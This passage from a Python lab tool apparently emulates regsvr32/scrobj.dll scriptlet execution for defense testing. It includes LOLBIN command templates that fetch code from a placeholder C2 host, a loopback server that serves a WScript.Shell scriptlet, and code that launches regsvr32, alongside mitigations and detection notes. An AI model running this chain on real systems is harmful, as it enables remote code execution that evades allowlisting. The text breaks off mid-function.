本段给出 `LOLBIN_CATALOG`：6 个系统自带二进制的固定对照数据，每项含 `binary`、`cli`（命令行模板）、`file`（所需文件）、`outbound`（默认是否可出网）、`subtech`（ATT&CK 子技术）与 `mitigation`（缓解措施）；`_md_code` 把模板包成 Markdown 行内代码并转义表格分隔符，`render_lolbin_table` 输出与上文「LOLBIN 对照表」一致的 6 列表格，`find_lolbin` 按可执行文件名查找对照项。数据只含占位符与文字说明，不含 URL、真实主机与可执行载荷。

```python
# regsvr32_chain_check.py 第 8/12 段：LOLBIN 对照目录与 Markdown 渲染
# 对照 5 个同类 LOLBIN，并列出本卡 regsvr32.exe 一行便于横向比较；每项字段与卡内表格一一对应。
LOLBIN_CATALOG: tuple[dict[str, str], ...] = (
    {
        "binary": "regsvr32.exe",
        "cli": 'regsvr32.exe /s /n /u /i:"http://<C2_HOST>:<LOCAL_PORT>/<FILE>.sct" scrobj.dll',
        "file": "`.sct` scriptlet（本地文件或 `/i:` 指定 URL）",
        "outbound": "是（`/i:` 指向 URL 时由 regsvr32 自身拉取）",
        "subtech": "`T1218.010`（Regsvr32）",
        "mitigation": "AppLocker/WDAC 限制 `regsvr32.exe` 与 `scrobj.dll`；ASR/Defender 规则拦截 scriptlet；监控 `/i:` + `scrobj.dll` + `http` 命令行组合",
    },
    {
        "binary": "cmstp.exe",
        "cli": "cmstp.exe /s <INF_FILE>",
        "file": "`.inf`（含 `[DefaultInstall]` 与命令/注册段）",
        "outbound": "否（默认只读本地 INF；INF 内命令可再发起网络访问）",
        "subtech": "`T1218.003`（CMSTP）",
        "mitigation": "AppLocker/WDAC 限制 `cmstp.exe`；监控 `cmstp.exe /s` 与非标准目录 INF；移除不必要 CMSTP 组件",
    },
    {
        "binary": "mshta.exe",
        "cli": "mshta.exe <HTA_URL>",
        "file": "`.hta`（HTML + JScript/VBScript，本地或 URL）",
        "outbound": "是（URL 参数或脚本内 `ServerXMLHTTP`/`XMLHttpRequest` 均可出网）",
        "subtech": "`T1218.005`（Mshta）",
        "mitigation": "AppLocker/WDAC 阻止 `mshta.exe`；限制 `.hta` 执行与下载区启动；监控命令行含 `http`、`.hta` 与子进程",
    },
    {
        "binary": "rundll32.exe",
        "cli": 'rundll32.exe javascript:"\\\\..\\\\mshtml,RunHTMLApplication"',
        "file": "无独立文件（`javascript:` 内联脚本，`mshtml` 解释）",
        "outbound": "是（脚本内可发起网络请求；新版 Windows 已限制该组合）",
        "subtech": "`T1218.011`（Rundll32）",
        "mitigation": "安装更新后系统限制 `javascript:`/`mshtml` 组合；监控 `rundll32.exe` 命令行含 `javascript:`、`mshtml`、`RunHTMLApplication`",
    },
    {
        "binary": "hh.exe",
        "cli": "hh.exe <CHM_FILE>",
        "file": "`.chm`（编译 HTML 帮助文件）",
        "outbound": "否（默认只读本地 CHM；CHM 内脚本/跳转可再联网）",
        "subtech": "`T1218.001`（Compiled HTML File）",
        "mitigation": "限制 `hh.exe` 与 `.chm` 来源；禁止从下载/临时目录打开；监控 `hh.exe` 父进程与子进程",
    },
    {
        "binary": "msiexec.exe",
        "cli": "msiexec.exe /i <MSI_URL>",
        "file": "`.msi`（Windows Installer 包，本地或 URL）",
        "outbound": "是（`/i` 参数可为 http(s) URL，由 `msiexec` 拉取）",
        "subtech": "`T1218.007`（Msiexec）",
        "mitigation": "AppLocker/WDAC 限制 `msiexec.exe`；经代理/防火墙限制 MSI 远程来源；监控 `msiexec.exe` 连网与子进程",
    },
)

def _md_code(text: str) -> str:
    """把文本包成 Markdown 行内代码并转义表格分隔符，供 --table 输出。"""
    return "`" + text.replace("|", "\\|") + "`"

def render_lolbin_table() -> str:
    """渲染 LOLBIN 对照 Markdown 表格（6 列，表头 + 分隔行 + 数据行）。"""
    header = "| LOLBIN | 命令行模板 | 所需文件 | 默认是否可出网 | ATT&CK 子技术 | 缓解措施 |"
    separator = "| --- | --- | --- | --- | --- | --- |"
    lines = [header, separator]
    for entry in LOLBIN_CATALOG:
        # 命令行模板用行内代码展示，保留 /i:"..." 引号与占位符写法
        cells = [
            _md_code(entry["binary"]),
            _md_code(entry["cli"]),
            entry["file"],
            entry["outbound"],
            entry["subtech"],
            entry["mitigation"],
        ]
        lines.append("| " + " | ".join(cells) + " |")
    return "\n".join(lines)

def find_lolbin(binary: str) -> dict[str, str] | None:
    """按可执行文件名查找对照项；未找到返回 None（区分大小写）。"""
    for entry in LOLBIN_CATALOG:
        if entry["binary"] == binary:
            return entry
    return None
```

条件：见卡头前提；`--table` 只把表格打印到 `stdout`，不解析 `.sct`、不写文件、不启动进程；目录项是静态文档数据，新增或修改条目时须同步本卡「LOLBIN 对照表」与自检断言。
检测/噪声：本段无独立系统行为；`--table` 产生一份 `stdout` 表格与一条 `table.printed` 日志；不产生网络连接、文件写入或子进程。

### 9. `regsvr32.exe` 命令行构造、失败码映射与进程启动

本段实现 `build_regsvr32_commandline`（远程 `regsvr32.exe /s /n /u /i:"<SCT_URL>" scrobj.dll` 与本地 `regsvr32.exe /s /i:"<SCT_FILE>" scrobj.dll` 两种模板，非法 `mode` 按 `E_ARG` 拒绝）、`map_launch_oserror`（WinError 1260 策略拦截与 WinError 5 归 `E_PERM(4)`，2/3 归 `E_NOT_FOUND(1)`，其余归 `E_INTERNAL(2)`）、`classify_regsvr32_exit` 与 `describe_regsvr32_exit`（按 32 位 HRESULT 把 `0x80004005` 归 `E_NET(2)`、`0x80070005` 归 `E_PERM(4)`、`0x80040154` 归 `E_VERIFY(3)`、`0x80070002`/`0x8007007E` 归 `E_NOT_FOUND(1)`），以及 `launch_regsvr32`：解析 PATH 中的 `regsvr32.exe`、本地模式要求 `.sct` 存在、记录 `launch.cmd`、以原始命令行字符串启动并等待 `--timeout`、记录策略拦截/代理拦截/超时与其他非 0 退出分支。

```python
# regsvr32_chain_check.py 第 9/12 段：regsvr32 命令行构造、失败码映射与进程启动
def build_regsvr32_commandline(cfg: Config, mode: str | None = None) -> str:
    """构造 regsvr32.exe 命令行：远程 /i:URL 与本地 /i:FILE 两种模板。

    远程模板：regsvr32.exe /s /n /u /i:"<SCT_URL>" scrobj.dll
    本地模板：regsvr32.exe /s /i:"<SCT_FILE>" scrobj.dll
    """
    selected = cfg.mode if mode is None else mode
    if selected == "remote":
        # 远程：/i: 传入 .sct URL，由 scrobj.dll 的 DllInstall 解析 scriptlet
        return f'regsvr32.exe /s /n /u /i:"{cfg.sct_url}" scrobj.dll'
    if selected == "local":
        # 本地：/i: 传入 .sct 文件路径，不访问网络
        return f'regsvr32.exe /s /i:"{cfg.sct_file}" scrobj.dll'
    raise CheckError(EXIT_ARG, "E_ARG", "mode 只能是 remote 或 local")

def map_launch_oserror(winerror: int | None) -> tuple[int, str, str]:
    """把 CreateProcess 失败映射为 D02 退出码/短码/原因；1260 表示策略拦截。"""
    if winerror == 1260:
        # ERROR_ACCESS_DISABLED_BY_POLICY：AppLocker/WDAC/SRP 拒绝启动 regsvr32.exe
        return EXIT_PERM, "E_PERM", "blocked by AppLocker/WDAC/SRP policy"
    if winerror in (2, 3):
        # ERROR_FILE_NOT_FOUND / ERROR_PATH_NOT_FOUND：PATH 中找不到 regsvr32.exe
        return EXIT_ARG, "E_NOT_FOUND", "regsvr32.exe not found in PATH"
    if winerror == 5:
        # ERROR_ACCESS_DENIED：ACL、安全软件或受限令牌拒绝创建进程
        return EXIT_PERM, "E_PERM", "access denied launching regsvr32.exe"
    # 其余错误统一归 E_INTERNAL(2)，不泄漏系统错误原文
    return EXIT_INTERNAL, "E_INTERNAL", "regsvr32 launch failed"

def classify_regsvr32_exit(returncode: int) -> tuple[int, str]:
    """按 32 位 HRESULT/退出码分类 regsvr32 结果：0 成功，其余映射 D02 退出码与短码。"""
    code32 = returncode & 0xFFFFFFFF
    if code32 == 0:
        return EXIT_OK, "E_OK"
    # 0x80004005 E_FAIL：/i: URL 拉取失败、被代理拦截或 scriptlet 执行失败
    if code32 == 0x80004005:
        return EXIT_INTERNAL, "E_NET"
    # 0x80070005 E_ACCESSDENIED：AppLocker/ASR/ACL 阻止 scrobj.dll 或脚本执行
    if code32 == 0x80070005:
        return EXIT_PERM, "E_PERM"
    # 0x80040154 REGDB_E_CLASSNOTREG：scrobj.dll 未注册或被策略禁用
    if code32 == 0x80040154:
        return EXIT_VERIFY, "E_VERIFY"
    # 0x80070002 / 0x8007007E：本地 .sct 或 scrobj.dll 缺失
    if code32 in (0x80070002, 0x8007007E):
        return EXIT_ARG, "E_NOT_FOUND"
    # 其他非 0 返回值按内部错误处理，保留原始 HRESULT 供日志排查
    return EXIT_INTERNAL, "E_INTERNAL"

def describe_regsvr32_exit(returncode: int) -> str:
    """把常见 regsvr32 退出码/HRESULT 转成可读原因，写进 launch.exit 日志。"""
    code32 = returncode & 0xFFFFFFFF
    if code32 == 0:
        return "regsvr32 exited normally"
    reasons = {
        0x80004005: "E_FAIL: /i: URL fetch blocked by proxy or scriptlet execution failed",
        0x80070005: "E_ACCESSDENIED: AppLocker/ASR or ACL denied scrobj.dll or script execution",
        0x80040154: "REGDB_E_CLASSNOTREG: scrobj.dll not registered or disabled by policy",
        0x80070002: "file not found: local .sct path missing",
        0x8007007E: "module not found: scrobj.dll unavailable",
    }
    reason = reasons.get(code32)
    if reason is not None:
        return f"0x{code32:08X} {reason}"
    return f"0x{code32:08X} regsvr32 returned non-zero"

def launch_regsvr32(cfg: Config, mode: str, timeout_seconds: int) -> int:
    """在 Windows 隔离靶场启动 regsvr32.exe 并记录命令、退出与拦截分支。"""
    if sys.platform != "win32":
        raise CheckError(EXIT_ARG, "E_ARG", "--launch 仅支持 Windows")
    # 先按 PATH 解析 regsvr32.exe，缺失时在启动前失败而不是误报成功
    exe = shutil.which("regsvr32.exe") or shutil.which("regsvr32")
    if not exe:
        raise CheckError(EXIT_ARG, "E_NOT_FOUND", "regsvr32.exe not found in PATH")
    # 本地模式要求 .sct 已存在；远程模式由 regsvr32 自行请求，不要求落盘
    if mode == "local" and not os.path.isfile(cfg.sct_file):
        raise CheckError(EXIT_ARG, "E_NOT_FOUND", "local .sct file not found; run --write first")
    display = build_regsvr32_commandline(cfg, mode)
    emit_log("INFO", "launch.cmd", EXIT_OK, "regsvr32 command: " + display)
    # 用解析到的绝对路径替换首段可执行文件名，保留 /i:"..." 原始引号形态
    resolved = subprocess.list2cmdline([exe]) + display[len("regsvr32.exe"):]
    try:
        # 以原始命令行字符串启动（Windows CreateProcess 语义），等待上限 --timeout
        completed = subprocess.run(resolved, timeout=timeout_seconds, check=False)
    except subprocess.TimeoutExpired as exc:
        # 超时通常来自代理等待、脚本阻塞或弹窗（/s 下少见），按 E_TIMEOUT(2) 退出
        emit_log("ERROR", "launch.timeout", 2,
                 f"regsvr32 did not exit within {timeout_seconds}s")
        raise CheckError(2, "E_TIMEOUT", "regsvr32 launch timed out") from exc
    except OSError as exc:
        winerror = getattr(exc, "winerror", None)
        code, short, reason = map_launch_oserror(winerror)
        # 1260 单独记 launch.blocked，便于与 AppLocker 事件 8004 对齐
        event_name = "launch.blocked" if winerror == 1260 else "launch.failed"
        emit_log("ERROR", event_name, code, reason,
                 err=f"{short}: winerror={winerror if winerror is not None else exc.errno}")
        raise CheckError(code, short, reason) from exc
    # 退出码按 32 位 HRESULT 解释；分类与日志原因共用同一转换
    code, short = classify_regsvr32_exit(completed.returncode)
    if code != EXIT_OK:
        code32 = completed.returncode & 0xFFFFFFFF
        reason = describe_regsvr32_exit(completed.returncode)
        # 权限/网络类失败记 ERROR，校验类失败记 WARN，均不当作成功
        level = "ERROR" if code in (EXIT_INTERNAL, EXIT_PERM) else "WARN"
        emit_log(level, "launch.exit", code, reason,
                 err=f"{short}: hresult=0x{code32:08X}")
        raise CheckError(code, short, reason)
    emit_log("INFO", "launch.exit", EXIT_OK, "regsvr32 exited normally")
    return EXIT_OK
```

条件：见卡头前提；`--launch` 只在 Windows 调用 PATH 中的 `regsvr32.exe`，本地模式要求 `<SCT_FILE>` 已存在，远程模式要求回环/私网地址并建议同时 `--serve`；`--timeout` 为等待上限，超时按 `E_TIMEOUT(2)` 返回；AppLocker/WDAC/SRP 在创建进程时拒绝会返回 WinError 1260（`E_PERM(4)`），`/i:` URL 被代理拦截通常返回 `0x80004005`（`E_NET(2)`）。
检测/噪声：成功启动产生 Sysmon 1 / 4688 的 `regsvr32.exe` 进程创建与命令行，远程模式伴随 Sysmon 3/22 到 `<C2_HOST>:<LOCAL_PORT>` 的连接与回环服务 `GET /<FILE>.sct`，本地模式通常无网络；`launch.cmd` 只记录程序自身构造的命令行，不含配置原文；被策略阻止创建进程时不产生 `regsvr32.exe` 进程，AppLocker 侧以事件 8004 为准；`subprocess.run` 超时会终止 `regsvr32.exe`，但不会回收它已启动的测试 `cmd.exe` 子进程，需在收尾核对。

### 10. 回环测试 HTTP 服务：提供 `.sct`

本段用 Python 标准库实现隔离靶场测试服务：`LabServerState` 保存 `.sct` 路由、响应字节、请求计数与互斥锁；`make_handler` 生成只响应 `GET`/`HEAD` 的处理器（其他方法 405，未匹配路由 404），在锁内递增计数并按 D02 记录 `http.request`（含 `remote_addr`、`bytes` 与截断的 User-Agent，不记查询串），响应 `Content-Type: text/xml; charset=utf-8`；`LabSctServer` 支持快速复用端口；`start_lab_server` 只绑定 `<LISTEN_HOST>:<LOCAL_PORT>`（绑定失败归 `E_PERM(4)`），`wait_lab_requests` 等待达到 `--max-requests` 或超时抛 `E_TIMEOUT(2)`（0 表示持续服务到 Ctrl+C），`stop_lab_server` 关闭服务并记请求总数。

```python
# regsvr32_chain_check.py 第 10/12 段：回环测试 HTTP 服务（提供 .sct）
@dataclass
class LabServerState:
    """回环测试服务共享状态：.sct 路由、响应字节、请求计数与互斥锁。"""

    sct_route: str
    sct_bytes: bytes
    count: int = 0
    lock: threading.Lock = field(default_factory=threading.Lock)

def make_handler(state: LabServerState) -> type[http.server.BaseHTTPRequestHandler]:
    """生成绑定到 state 的请求处理器类；只响应 GET/HEAD 的 .sct 路由，其余 404/405。"""

    class LabSctHandler(http.server.BaseHTTPRequestHandler):
        server_version = "CSKF-Lab-SCT/1.0"
        protocol_version = "HTTP/1.1"

        def log_message(self, fmt: str, *args: Any) -> None:
            # 关闭 BaseHTTPRequestHandler 默认 stderr 文本日志，统一改用 JSON Lines
            return

        def _respond(self, status: int, content_type: str, body: bytes,
                     head_only: bool) -> None:
            """写状态行、长度头与响应体；HEAD 只发头部不发正文。"""
            self.send_response(status)
            self.send_header("Content-Type", content_type)
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store")
            self.send_header("Connection", "close")
            # 显式关闭连接，避免 HTTP/1.1 保持连接等待下一个请求
            self.close_connection = True
            self.end_headers()
            if not head_only and body:
                self.wfile.write(body)

        def _dispatch(self, method: str, head_only: bool) -> None:
            """按路径分发 .sct，并记录 http.request 事件（不记查询串）。"""
            parts = urllib.parse.urlsplit(self.path)
            route = parts.path
            # 方法、路由与响应体三选一，其他方法与非白名单路径返回错误状态
            if method not in ("GET", "HEAD"):
                status, content_type, body = 405, "text/plain; charset=utf-8", b"method not allowed\n"
            elif route == state.sct_route:
                status, content_type, body = 200, "text/xml; charset=utf-8", state.sct_bytes
            else:
                status, content_type, body = 404, "text/plain; charset=utf-8", b"not found\n"
            # 请求计数在锁内递增，供 wait_lab_requests 判断是否达到 --max-requests
            with state.lock:
                state.count += 1
            # User-Agent 截断到 128 字符，避免异常头放大日志
            user_agent = self.headers.get("User-Agent", "")[:128]
            peer = f"{self.client_address[0]}:{self.client_address[1]}"
            emit_log("INFO", "http.request", EXIT_OK,
                     f"{method} {route} status={status} ua={user_agent}",
                     remote_addr=peer, bytes_count=len(body) if status == 200 else 0)
            try:
                self._respond(status, content_type, body, head_only)
            except (BrokenPipeError, ConnectionResetError):
                # 客户端提前断开（如 regsvr32 取完即关）不改变服务端退出码
                emit_log("DEBUG", "http.peer_closed", EXIT_OK,
                         "client closed connection early")

        def do_GET(self) -> None:
            self._dispatch("GET", False)

        def do_HEAD(self) -> None:
            self._dispatch("HEAD", True)

        def do_POST(self) -> None:
            self._dispatch("POST", False)

        def do_PUT(self) -> None:
            self._dispatch("PUT", False)

    return LabSctHandler

class LabSctServer(http.server.ThreadingHTTPServer):
    """回环测试 HTTP 服务：守护线程处理请求，允许快速重启绑定同一端口。"""

    daemon_threads = True
    allow_reuse_address = True

def start_lab_server(cfg: Config, sct_bytes: bytes) -> tuple[LabSctServer, threading.Thread, LabServerState]:
    """在 listen_host:local_port 启动回环测试服务并返回服务、线程与状态。"""
    # 服务端固定提供 /<FILE>.sct 单个路由，内容为生成或写入的 .sct
    route = "/" + basename_any(cfg.sct_file)
    state = LabServerState(sct_route=route, sct_bytes=sct_bytes)
    handler = make_handler(state)
    # IPv6 字面量绑定需要 AF_INET6，其余使用 AF_INET
    family = socket.AF_INET6 if ":" in cfg.listen_host else socket.AF_INET
    class BoundServer(LabSctServer):
        address_family = family
    try:
        server = BoundServer((cfg.listen_host, cfg.local_port), handler)
    except OSError as exc:
        # 端口占用或绑定被拒按 D02 归 E_PERM(4)，不打印原始 errno 文本
        reason = "address in use" if exc.errno == errno.EADDRINUSE else "bind denied"
        raise CheckError(EXIT_PERM, "E_PERM", f"loopback server bind failed: {reason}") from exc
    # 后台线程运行 serve_forever，主线程继续启动 regsvr32 或等待请求
    thread = threading.Thread(target=server.serve_forever, kwargs={"poll_interval": 0.1},
                              daemon=True, name="cskf-lab-sct")
    thread.start()
    emit_log("INFO", "server.listen", EXIT_OK,
             f"loopback server listening on http://{cfg.listen_host}:"
             f"{cfg.local_port} routes={route}")
    return server, thread, state

def wait_lab_requests(state: LabServerState, max_requests: int, timeout_seconds: int) -> None:
    """等待收到 max_requests 个请求；0 表示持续运行到 Ctrl+C，超时抛 E_TIMEOUT(2)。"""
    if max_requests == 0:
        # 持续服务模式由 Ctrl+C 结束，主循环周期性让出 CPU
        while True:
            time.sleep(0.2)
    deadline = time.monotonic() + timeout_seconds
    while time.monotonic() < deadline:
        with state.lock:
            count = state.count
        if count >= max_requests:
            return
        time.sleep(0.05)
    # 超时仍未收到预期请求数：记 ERROR 并按 E_TIMEOUT(2) 拒绝
    with state.lock:
        count = state.count
    emit_log("ERROR", "server.timeout", 2,
             f"expected {max_requests} requests, received {count} in {timeout_seconds}s")
    raise CheckError(2, "E_TIMEOUT", f"loopback server received {count}/{max_requests} requests")

def stop_lab_server(server: LabSctServer, thread: threading.Thread,
                    state: LabServerState) -> None:
    """停止回环测试服务并关闭监听套接字，记录最终请求计数。"""
    server.shutdown()
    server.server_close()
    # 等待服务线程退出，避免进程结束前仍有日志写入
    thread.join(timeout=2)
    emit_log("INFO", "server.stop", EXIT_OK, f"loopback server stopped: requests={state.count}")
```

条件：见卡头前提；服务只绑定回环或私网地址与 `<LOCAL_PORT>`，绑定失败（端口占用、权限不足）退出 4（`E_PERM`）；`--max-requests` 大于 0 时在 `--timeout` 内未收满按退出 2（`E_TIMEOUT`），为 0 时持续运行到 Ctrl+C；远程模式完整链通常为一次 `GET /<FILE>.sct`，默认 `--max-requests 1` 与之匹配。
检测/噪声：服务端产生监听套接字与本机 HTTP 请求（主机防火墙/EDR 可见回环监听与连接），日志记录 `server.listen`、`http.request`（含 `remote_addr` 与响应字节数）与 `server.stop`；仅用于隔离靶场，不绑定公网地址，不提供 TLS；`http.request` 不记录请求头其他字段与查询串。

### 11. 离线自检：模板、对照表、命令行与失败码断言

本段实现 `require` 与 `expect_check`/`expect_verify`/`expect_arg` 断言辅助，以及 `selftest_templates` 与 `selftest_catalog_and_commands`：校验 `.sct` 模板骨架与需求行一致、含双引号与反斜杠的测试命令转义后仍通过校验、篡改 GUID/脚本语言/调用函数/残留占位符/畸形 XML/`DOCTYPE` 均按 `E_VERIFY(3)` 拒绝；校验 6 行 LOLBIN 对照目录、`render_lolbin_table` 行数与 ATT&CK 编号、两种 `regsvr32` 命令行精确匹配、`WinError` 映射与 `0x80004005`/`0x80070005`/`0x80040154`/`0x80070002` 分类、15 组非法配置值按 `E_ARG(1)` 拒绝、GUID 规范化与 `local_port` 合并/类型分支。

```python
# regsvr32_chain_check.py 第 11/12 段：离线自检
def require(condition: bool, detail: str) -> None:
    """自检断言：失败抛 CheckError(E_VERIFY)，不使用会被 -O 移除的 assert。"""
    if not condition:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", f"自检断言失败：{detail}")

def expect_check(fn: Callable[[], Any], code: int, detail: str) -> None:
    """断言调用抛 CheckError 且退出码等于期望值。"""
    try:
        fn()
    except CheckError as exc:
        require(exc.code == code, f"{detail}: expected code {code}, got {exc.code}")
        return
    raise CheckError(EXIT_VERIFY, "E_VERIFY", f"自检断言失败：{detail} 未抛错")

def expect_verify(fn: Callable[[], Any], detail: str) -> None:
    """断言调用按 E_VERIFY(3) 拒绝。"""
    expect_check(fn, EXIT_VERIFY, detail)

def expect_arg(fn: Callable[[], Any], detail: str) -> None:
    """断言调用按 E_ARG(1) 拒绝。"""
    expect_check(fn, EXIT_ARG, detail)

def selftest_templates(cfg: Config) -> None:
    """离线校验 .sct 生成、结构字段、命令转义与篡改拒绝分支。"""
    text = build_sct(cfg)
    report = validate_sct_text(text, cfg)
    # 1) 模板骨架与需求行一致：XML 声明、scriptlet、registration、JScript CDATA
    require(text.startswith('<?xml version="1.0"?><scriptlet><registration classid="{'),
            "sct 头部骨架")
    require(f'classid="{guid_braced(cfg.guid)}"' in text, "sct classid")
    require('<script language="JScript"><![CDATA[ new ActiveXObject("WScript.Shell").Run(' in text,
            "sct JScript CDATA")
    require(text.endswith('",0,false); ]]></script></registration></scriptlet>'), "sct 尾部骨架")
    require(report.language == "JScript" and report.script_bytes > 0, "sct 解析摘要")
    emit_log("DEBUG", "selftest.sct", EXIT_OK, "sct template ok")
    # 2) 命令含双引号与反斜杠时按 JScript 规则转义，仍能通过静态校验
    tricky_cfg = replace(cfg, command='cmd.exe /c echo "cskf lab" > "%TEMP%\\cskf-marker.txt"')
    tricky_text = build_sct(tricky_cfg)
    validate_sct_text(tricky_text, tricky_cfg)
    require('\\"' in tricky_text and "\\\\" in tricky_text, "命令转义失败")
    # 3) 篡改 GUID、脚本语言、调用函数、残留占位符与畸形 XML 都必须被拒绝
    tampered_guid = text.replace(cfg.guid, "00000000-0000-0000-0000-000000000000")
    expect_verify(lambda: validate_sct_text(tampered_guid, cfg), "篡改 GUID")
    tampered_lang = text.replace('language="JScript"', 'language="VBScript"')
    expect_verify(lambda: validate_sct_text(tampered_lang, cfg), "篡改脚本语言")
    tampered_call = text.replace("WScript.Shell", "Scripting.FileSystemObject")
    expect_verify(lambda: validate_sct_text(tampered_call, cfg), "篡改调用")
    leftover = text.replace("</scriptlet>", "<GUID></scriptlet>")
    expect_verify(lambda: validate_sct_text(leftover, cfg), "残留占位符")
    malformed = text.replace("</scriptlet>", "")
    expect_verify(lambda: validate_sct_text(malformed, cfg), "畸形 XML")
    doctype = ('<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e "x">]>'
               + text[len('<?xml version="1.0"?>'):])
    expect_verify(lambda: validate_sct_text(doctype, cfg), "DOCTYPE 声明")

def selftest_catalog_and_commands(cfg: Config) -> None:
    """离线校验 LOLBIN 对照表、两种 regsvr32 命令行、失败码映射与配置校验分支。"""
    # 1) 对照表含 regsvr32 与 5 个同类 LOLBIN，共 6 行且字段非空
    binaries = [entry["binary"] for entry in LOLBIN_CATALOG]
    require(binaries == ["regsvr32.exe", "cmstp.exe", "mshta.exe",
                         "rundll32.exe", "hh.exe", "msiexec.exe"], "LOLBIN 列表")
    for entry in LOLBIN_CATALOG:
        for key in ("cli", "file", "outbound", "subtech", "mitigation"):
            require(bool(entry[key]), f"{entry['binary']} 缺少 {key}")
    table = render_lolbin_table()
    require(table.count("\n") == len(LOLBIN_CATALOG) + 1, "对照表行数")
    require("T1218.010" in table and "T1218.005" in table and "T1218.011" in table,
            "ATT&CK 回填")
    require(find_lolbin("mshta.exe") is not None and find_lolbin("nope.exe") is None,
            "find_lolbin")
    # 2) 两种命令行模板与需求行一致；非法 mode 按 E_ARG 拒绝
    remote_cmd = build_regsvr32_commandline(cfg, "remote")
    require(remote_cmd == f'regsvr32.exe /s /n /u /i:"{cfg.sct_url}" scrobj.dll',
            "远程命令行")
    require("/i:" in remote_cmd and "scrobj.dll" in remote_cmd and "http://" in remote_cmd,
            "远程特征")
    local_cmd = build_regsvr32_commandline(cfg, "local")
    require(local_cmd == f'regsvr32.exe /s /i:"{cfg.sct_file}" scrobj.dll', "本地命令行")
    expect_arg(lambda: build_regsvr32_commandline(cfg, "other"), "非法 mode")
    # 3) 失败码映射：策略拦截、代理拦截 0x80004005、权限拒绝、类未注册
    require(map_launch_oserror(1260)[:2] == (EXIT_PERM, "E_PERM"), "1260 映射")
    require(map_launch_oserror(2)[:2] == (EXIT_ARG, "E_NOT_FOUND"), "2 映射")
    require(map_launch_oserror(5)[:2] == (EXIT_PERM, "E_PERM"), "5 映射")
    require(map_launch_oserror(32)[:2] == (EXIT_INTERNAL, "E_INTERNAL"), "其他映射")
    require(classify_regsvr32_exit(0) == (EXIT_OK, "E_OK"), "退出码 0")
    require(classify_regsvr32_exit(0x80004005) == (EXIT_INTERNAL, "E_NET"), "0x80004005")
    require(classify_regsvr32_exit(-2147467259) == (EXIT_INTERNAL, "E_NET"),
            "0x80004005 负值")
    require(classify_regsvr32_exit(0x80070005) == (EXIT_PERM, "E_PERM"), "0x80070005")
    require(classify_regsvr32_exit(0x80040154) == (EXIT_VERIFY, "E_VERIFY"), "0x80040154")
    require(classify_regsvr32_exit(0x80070002) == (EXIT_ARG, "E_NOT_FOUND"), "0x80070002")
    require(classify_regsvr32_exit(0x12345678) == (EXIT_INTERNAL, "E_INTERNAL"),
            "未知 HRESULT")
    require("proxy" in describe_regsvr32_exit(0x80004005), "0x80004005 说明")
    # 4) 非法配置值必须按 E_ARG(1) 拒绝：文件、URL、GUID、命令、主机与枚举
    base = {
        "sct_file": cfg.sct_file, "sct_url": cfg.sct_url, "guid": cfg.guid,
        "command": cfg.command, "c2_host": cfg.c2_host,
        "listen_host": cfg.listen_host, "local_port": cfg.local_port,
        "mode": cfg.mode, "log_level": cfg.log_level,
    }
    bad_cases = [
        ("sct_file", "./out/lab.txt"),
        ("sct_url", "ftp://127.0.0.1:8080/lab.sct"),
        ("sct_url", "https://127.0.0.1:8080/lab.sct"),
        ("sct_url", "http://lab.invalid:8080/lab.sct"),
        ("sct_url", "http://lab-user@127.0.0.1:8080/lab.sct"),
        ("sct_url", "http://127.0.0.1:8080/other.sct"),
        ("sct_url", "http://127.0.0.1:8081/lab.sct"),
        ("sct_url", "http://127.0.0.1:8080/lab.sct?x=1"),
        ("guid", "not-a-guid"),
        ("command", "cmd.exe /c echo <bad>"),
        ("command", "cmd.exe /c echo ]]>"),
        ("c2_host", "lab.invalid"),
        ("listen_host", "0.0.0.0"),
        ("mode", "hta"),
        ("log_level", "TRACE"),
    ]
    for field_name, bad_value in bad_cases:
        values = dict(base)
        values[field_name] = bad_value
        expect_arg(lambda values=values: validate_config_values(values),
                   f"{field_name}={bad_value}")
    # 合法 GUID 带花括号和小写时应被规范化，不改变其余字段
    braced = dict(base)
    braced["guid"] = "{" + cfg.guid.lower() + "}"
    validate_config_values(braced)
    require(braced["guid"] == cfg.guid, "GUID 规范化")
    # local_port：命令行合法值可用，越界 E_ARG，JSON 类型不符 E_VERIFY（传入空环境字典隔离宿主环境变量）
    require(merge_port({"local_port": "8081"}, {}, {}) == 8081, "local_port 命令行")
    expect_arg(lambda: merge_port({}, {"local_port": 0}, {}), "local_port 越界")
    expect_verify(lambda: merge_port({}, {"local_port": "8080"}, {}), "local_port 类型")

def run_selftest(cfg: Config) -> int:
    """运行全部离线自检：不写文件、不监听端口、不启动 regsvr32.exe。"""
    emit_log("INFO", "selftest.begin", EXIT_OK, "offline regsvr32 scriptlet self-check")
    selftest_templates(cfg)
    selftest_catalog_and_commands(cfg)
    emit_log("INFO", "selfcheck.ok", EXIT_OK,
             "offline regsvr32 self-check passed (no network, no regsvr32)")
    print(f"self-check ok: lolbins={len(LOLBIN_CATALOG)} sct={basename_any(cfg.sct_file)} "
          f"mode={cfg.mode} local_port={cfg.local_port} writes=0 network=0")
    return EXIT_OK
```

条件：见卡头前提；`--selftest` 只在内存生成、解析与断言，不调用 `--write`/`--serve`/`--launch` 路径，不访问文件系统（除配置读取）与网络；测试字符串中的 `lab.invalid` 为保留无效域名，仅用于验证非本地主机拒绝分支，不发起解析或连接。
检测/噪声：本段仅产生 `stderr` JSON Lines（`selftest.begin`、DEBUG 级 `selftest.sct`、`selfcheck.ok`）与一行 `stdout` 摘要；不写文件、不监听端口、不启动 `regsvr32.exe`；断言失败按 `E_VERIFY(3)` 经 `main` 记 `fatal`。

### 12. 动作执行、写文件与入口 `main`

本段实现 `write_sct_file`、`execute` 与 `main`：`write_sct_file` 先生成并校验 `.sct`，已存在且未加 `--force` 时拒绝，创建父目录后写入并记 `sct.written`；`execute` 收集 `--selftest`/`--write`/`--serve`/`--launch`/`--table` 动作（全未指定时默认自检），在动作前检查 `--launch` 仅在 Windows、`--serve` 仅 `remote` 模式，`--table` 输出对照表，未 `--write` 时只在内存生成 `.sct` 供服务/启动使用，`try/finally` 保证回环服务在启动失败时也被停止（带 `--launch` 且 `--max-requests 0` 时跳过等待）；`main` 解析参数、`--help` 打印用法退出 0、加载配置并调用 `execute`，把 `CheckError` 转为对应退出码（1–4）与 `fatal` 日志，`KeyboardInterrupt` 记 `interrupted` 返回 0，其他未预期异常只记异常类名并按 `E_INTERNAL(2)` 返回 2。

```python
# regsvr32_chain_check.py 第 12/12 段：动作执行、写文件与入口 main
def write_sct_file(cfg: Config, opts: CliOptions) -> bytes:
